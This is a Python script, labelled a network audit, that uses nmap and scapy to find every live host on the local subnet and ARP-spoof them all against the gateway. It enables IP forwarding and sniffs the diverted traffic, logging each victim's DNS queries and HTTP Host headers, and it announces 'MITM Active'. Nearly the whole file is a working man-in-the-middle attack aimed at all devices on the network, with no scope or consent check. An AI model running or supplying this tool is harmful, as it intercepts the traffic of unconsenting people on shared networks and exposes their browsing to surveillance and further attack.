#!/usr/bin/env python3
import sys, time, os, threading, logging, socket, nmap
from scapy.all import *

# Logging to the logs folder
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(message)s',
    handlers=[logging.FileHandler("logs/network_audit.log"), logging.StreamHandler(sys.stdout)]
)
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
conf.verb = 0
IFACE = "en0" 

def get_local_network():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('8.8.8.8', 1))
        local_ip = s.getsockname()[0]
    except Exception:
        local_ip = socket.gethostbyname(socket.gethostname())
    finally: s.close()
    return local_ip.rsplit('.', 1)[0] + ".0/24"

def scan_network(network):
    nm = nmap.PortScanner()
    logging.info(f"[*] Scanning: {network}...")
    nm.scan(hosts=network, arguments="-sn")
    return [host for host in nm.all_hosts() if nm[host].state() == "up"]

class AuditManager:
    def __init__(self, interface, gateway_ip):
        self.interface, self.gateway_ip = interface, gateway_ip
        self.gateway_mac = self.get_mac(gateway_ip)
        self.active_targets = []
        if not self.gateway_mac:
            logging.error("[-] Gateway MAC failed. Exit."); sys.exit(1)

    def get_mac(self, ip):
        pkt = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip)
        ans, _ = srp(pkt, timeout=2, retry=1, iface=self.interface, verbose=False)
        for _, rcv in ans: return rcv.hwsrc
        return None

    def add_targets(self, ip_list):
        my_ip = socket.gethostbyname(socket.gethostname())
        for ip in ip_list:
            if ip == self.gateway_ip or ip == my_ip: continue
            mac = self.get_mac(ip)
            if mac: self.active_targets.append({'ip': ip, 'mac': mac})

    def spoof(self):
        for target in self.active_targets:
            sendp(Ether(dst=target['mac'])/ARP(op=2, pdst=target['ip'], hwdst=target['mac'], psrc=self.gateway_ip), verbose=False)
            sendp(Ether(dst=self.gateway_mac)/ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=target['ip']), verbose=False)

    def restore(self):
        for target in self.active_targets:
            sendp(Ether(dst=target['mac'])/ARP(op=2, pdst=target['ip'], hwdst=target['mac'], psrc=self.gateway_ip, hwsrc=self.gateway_mac), count=2, verbose=False)
            sendp(Ether(dst=self.gateway_mac)/ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=target['ip'], hwsrc=target['mac']), count=2, verbose=False)

def process_packet(pkt):
    if pkt.haslayer(DNSQR):
        logging.info(f"[DNS] {pkt[IP].src} -> {pkt[DNSQR].qname.decode()}")
    elif pkt.haslayer(Raw):
        load = pkt[Raw].load.decode(errors='ignore')
        if "Host: " in load:
            host = load.split("Host: ")[1].split("\r\n")[0]
            logging.info(f"[HTTP] {pkt[IP].src} -> {host}")

if __name__ == "__main__":
    if os.getuid() != 0: print("Run with sudo!"); sys.exit(1)
    net_range = get_local_network()
    manager = AuditManager(IFACE, "192.168.1.254")
    manager.add_targets(scan_network(net_range))
    os.system("sysctl -w net.inet.ip.forwarding=1")
    sniff_thread = threading.Thread(target=lambda: sniff(iface=IFACE, filter="udp port 53 or tcp port 80", prn=process_packet, store=0), daemon=True)
    sniff_thread.start()
    try:
        logging.info(f"[!] MITM Active on {len(manager.active_targets)} targets.")
        while True: manager.spoof(); time.sleep(2)
    except KeyboardInterrupt:
        manager.restore(); os.system("sysctl -w net.inet.ip.forwarding=0")
        logging.info("[+] Done.")
